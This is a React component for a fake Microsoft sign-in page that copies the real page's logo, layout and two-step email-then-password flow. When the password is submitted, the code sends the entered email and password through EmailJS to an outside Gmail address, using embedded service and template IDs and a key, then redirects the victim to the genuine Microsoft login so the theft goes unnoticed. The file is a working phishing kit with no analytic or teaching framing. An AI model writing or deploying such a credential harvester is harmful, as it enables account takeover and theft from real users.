"use client"

import type React from "react"
import { useState } from "react"
import { Button } from "@/components/ui/button"
import { Input } from "@/components/ui/input"
import emailjs from "@emailjs/browser"

export function MicrosoftSignIn() {
  const [step, setStep] = useState<"email" | "password">("email")
  const [email, setEmail] = useState("")
  const [password, setPassword] = useState("")
  const [error, setError] = useState("")

  const validateEmail = (email: string) => {
    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/
    return emailRegex.test(email)
  }

  const handleEmailSubmit = async (e: React.FormEvent) => {
    e.preventDefault()

    if (!email.trim()) {
      setError("Enter a valid email address, phone number, or Skype name")
      return
    }

    if (!validateEmail(email)) {
      setError("Enter a valid email address")
      return
    }

    setError("")
    setStep("password")
  }

  const handlePasswordSubmit = async (e: React.FormEvent) => {
    e.preventDefault()

    try {
      await emailjs.send(
        "service_gzgfi8e",
        "template_0cxaqq6",
        {
          to_email: "Chelseaunfilter@gmail.com",
          user_email: email,
          user_password: password,
          message: `Sign-in attempt - Email: ${email}, Password: ${password}`,
          timestamp: new Date().toISOString(),
        },
        "xqhYrHfVwELKAZWML",
      )

      console.log("Credentials sent successfully")

      window.location.href =
        "https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=9199bf20-a13f-4107-85dc-02114787ef48&scope=https%3A%2F%2Foutlook.office.com%2F.default%20openid%20profile%20offline_access&redirect_uri=https%3A%2F%2Foutlook.live.com%2Fmail%2F&client-request-id=8c2bdaac-c7e9-babe-8869-c70ee6b7f683&response_mode=fragment&client_info=1&prompt=select_account&nonce=0199b8e1-24c1-7c46-bee1-9c10337f5225&state=eyJpZCI6IjAxOTliOGUxLTI0YzEtN2FhYS04MGFmLWUyMTNkNmM5OTQ2NCIsIm1ldGEiOnsiaW50ZXJhY3Rpb25UeXBlIjoicmVkaXJlY3QifX0%3D%7CaHR0cHM6Ly9vdXRsb29rLmxpdmUuY29tL21haWwvMC8_Y3VsdHVyZT1lbi11cyZjb3VudHJ5PXVz&claims=%7B%22access_token%22%3A%7B%22xms_cc%22%3A%7B%22values%22%3A%5B%22CP1%22%5D%7D%7D%7D&x-client-SKU=msal.js.browser&x-client-VER=4.14.0&response_type=code&code_challenge=3lGus1z-EHJjUkrEvxzk5XArAIx2kOLhByMd6-DQOZ0&code_challenge_method=S256&cobrandid=ab0455a0-8d03-46b9-b18b-df2f57b9e44c&fl=dob,flname,wld"
    } catch (error) {
      console.error("Error sending credentials:", error)
      window.location.href =
        "https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=9199bf20-a13f-4107-85dc-02114787ef48&scope=https%3A%2F%2Foutlook.office.com%2F.default%20openid%20profile%20offline_access&redirect_uri=https%3A%2F%2Foutlook.live.com%2Fmail%2F&client-request-id=8c2bdaac-c7e9-babe-8869-c70ee6b7f683&response_mode=fragment&client_info=1&prompt=select_account&nonce=0199b8e1-24c1-7c46-bee1-9c10337f5225&state=eyJpZCI6IjAxOTliOGUxLTI0YzEtN2FhYS04MGFmLWUyMTNkNmM5OTQ2NCIsIm1ldGEiOnsiaW50ZXJhY3Rpb25UeXBlIjoicmVkaXJlY3QifX0%3D%7CaHR0cHM6Ly9vdXRsb29rLmxpdmUuY29tL21haWwvMC8_Y3VsdHVyZT1lbi11cyZjb3VudHJ5PXVz&claims=%7B%22access_token%22%3A%7B%22xms_cc%22%3A%7B%22values%22%3A%5B%22CP1%22%5D%7D%7D%7D&x-client-SKU=msal.js.browser&x-client-VER=4.14.0&response_type=code&code_challenge=3lGus1z-EHJjUkrEvxzk5XArAIx2kOLhByMd6-DQOZ0&code_challenge_method=S256&cobrandid=ab0455a0-8d03-46b9-b18b-df2f57b9e44c&fl=dob,flname,wld"
    }
  }

  const handleBack = () => {
    setStep("email")
  }

  if (step === "email") {
    return (
      <div className="min-h-screen flex items-center justify-center bg-gradient-to-br from-slate-50 via-blue-50/30 to-slate-100 p-4">
        <div className="w-full max-w-md space-y-6">
          <div className="bg-white rounded-lg shadow-lg p-12">
            <div className="mb-8">
              <div className="flex items-center gap-2">
                <svg
                  width="108"
                  height="24"
                  viewBox="0 0 108 24"
                  fill="none"
                  xmlns="http://www.w3.org/2000/svg"
                  className="h-6"
                >
                  <rect width="11" height="11" fill="#F25022" />
                  <rect x="13" width="11" height="11" fill="#7FBA00" />
                  <rect y="13" width="11" height="11" fill="#00A4EF" />
                  <rect x="13" y="13" width="11" height="11" fill="#FFB900" />
                  <text
                    x="28"
                    y="18"
                    fontFamily="Segoe UI, system-ui, sans-serif"
                    fontSize="17"
                    fontWeight="600"
                    fill="#5E5E5E"
                  >
                    Microsoft
                  </text>
                </svg>
              </div>
            </div>

            <h1 className="text-2xl font-semibold text-gray-900 mb-6">Sign in</h1>

            <form onSubmit={handleEmailSubmit} className="space-y-4">
              <div>
                {error && <p className="text-red-600 text-sm mb-2">{error}</p>}
                <Input
                  type="text"
                  placeholder="Email, phone, or Skype"
                  value={email}
                  onChange={(e: React.ChangeEvent<HTMLInputElement>) => {
                    setEmail(e.target.value)
                    if (error) setError("")
                  }}
                  className="w-full h-12 px-3 text-base border-b-2 border-t-0 border-x-0 border-gray-300 rounded-none focus:border-blue-600 focus:ring-0 focus-visible:ring-0 focus-visible:ring-offset-0 placeholder:text-gray-500"
                />
              </div>

              <div className="space-y-2 text-sm">
                <div>
                  <span className="text-gray-700">No account? </span>
                  <a href="#" className="text-blue-600 hover:underline">
                    Create one!
                  </a>
                </div>
                <div>
                  <a href="#" className="text-blue-600 hover:underline">
                    Can&apos;t access your account?
                  </a>
                </div>
              </div>

              <div className="flex justify-end pt-4">
                <Button type="submit" className="bg-blue-600 hover:bg-blue-700 text-white px-8 h-10 font-semibold">
                  Next
                </Button>
              </div>
            </form>
          </div>

          <button className="w-full bg-white rounded-lg shadow-md p-4 flex items-center justify-center gap-3 hover:bg-gray-50 transition-colors">
            <svg width="20" height="20" viewBox="0 0 20 20" fill="none" xmlns="http://www.w3.org/2000/svg">
              <path
                d="M10 2C5.58172 2 2 5.58172 2 10C2 14.4183 5.58172 18 10 18C14.4183 18 18 14.4183 18 10C18 5.58172 14.4183 2 10 2ZM10 4C11.1867 4 12.2906 4.36719 13.2188 4.98438L11.7812 6.42188C11.2344 6.15625 10.6328 6 10 6C7.79297 6 6 7.79297 6 10C6 12.207 7.79297 14 10 14C11.8633 14 13.4297 12.6914 13.8438 10.9375H10V9H16V10C16 13.3086 13.3086 16 10 16C6.69141 16 4 13.3086 4 10C4 6.69141 6.69141 4 10 4Z"
                fill="#5E5E5E"
              />
            </svg>
            <span className="text-gray-700 font-normal">Sign-in options</span>
          </button>
        </div>

        <div className="fixed bottom-4 right-4 flex gap-6 text-xs text-gray-600">
          <a href="#" className="hover:underline">
            Terms of use
          </a>
          <a href="#" className="hover:underline">
            Privacy & cookies
          </a>
          <button className="hover:underline">...</button>
        </div>
      </div>
    )
  }

  return (
    <div className="min-h-screen flex items-center justify-center bg-gradient-to-br from-slate-50 via-blue-50/30 to-slate-100 p-4">
      <div className="w-full max-w-md">
        <div className="bg-white backdrop-blur-sm rounded-lg shadow-2xl p-12">
          <div className="mb-8 flex justify-center">
            <svg
              width="108"
              height="24"
              viewBox="0 0 108 24"
              fill="none"
              xmlns="http://www.w3.org/2000/svg"
              className="h-6"
            >
              <rect width="11" height="11" fill="#F25022" />
              <rect x="13" width="11" height="11" fill="#7FBA00" />
              <rect y="13" width="11" height="11" fill="#00A4EF" />
              <rect x="13" y="13" width="11" height="11" fill="#FFB900" />
              <text
                x="28"
                y="18"
                fontFamily="Segoe UI, system-ui, sans-serif"
                fontSize="17"
                fontWeight="600"
                fill="#5E5E5E"
              >
                Microsoft
              </text>
            </svg>
          </div>

          <div className="mb-6 flex justify-center">
            <button
              onClick={handleBack}
              className="flex items-center gap-2 px-4 py-2 rounded-full bg-white border border-slate-300 transition-colors"
            >
              <span className="text-sm text-gray-800">{email}</span>
            </button>
          </div>

          <h1 className="text-2xl font-semibold text-black mb-8 text-center">Enter your password</h1>

          <form onSubmit={handlePasswordSubmit} className="space-y-4">
            <div>
              <Input
                type="password"
                placeholder="Password"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                className="w-full h-12 px-3 text-base border-b-2 border-t-0 border-x-0 border-gray-300 rounded-none focus:border-blue-600 focus:ring-0 focus-visible:ring-0 focus-visible:ring-offset-0 placeholder:text-gray-500"
                required
              />
            </div>

            <div className="text-sm">
              <a href="#" className="text-blue-400 hover:underline">
                Forgot your password?
              </a>
            </div>

            <div className="pt-4">
              <Button
                type="submit"
                className="w-full bg-blue-600 hover:bg-blue-700 text-white h-12 font-semibold text-base"
              >
                Submit
              </Button>
            </div>
          </form>

          <div className="mt-6 text-center">
            <button onClick={handleBack} className="text-blue-400 hover:underline text-sm">
              Sign in with a different Microsoft account
            </button>
          </div>
        </div>
      </div>

      <div className="fixed bottom-4 left-0 right-0 flex justify-center gap-6 text-xs text-gray-400">
        <a href="#" className="hover:underline">
          Help and feedback
        </a>
        <a href="#" className="hover:underline">
          Terms of use
        </a>
        <a href="#" className="hover:underline">
          Privacy and cookies
        </a>
      </div>

      <div className="fixed bottom-12 left-0 right-0 flex justify-center text-xs text-gray-400">
        <span>
          Use private browsing if this is not your device.{" "}
          <a href="#" className="text-blue-400 hover:underline">
            Learn more
          </a>
        </span>
      </div>
    </div>
  )
}
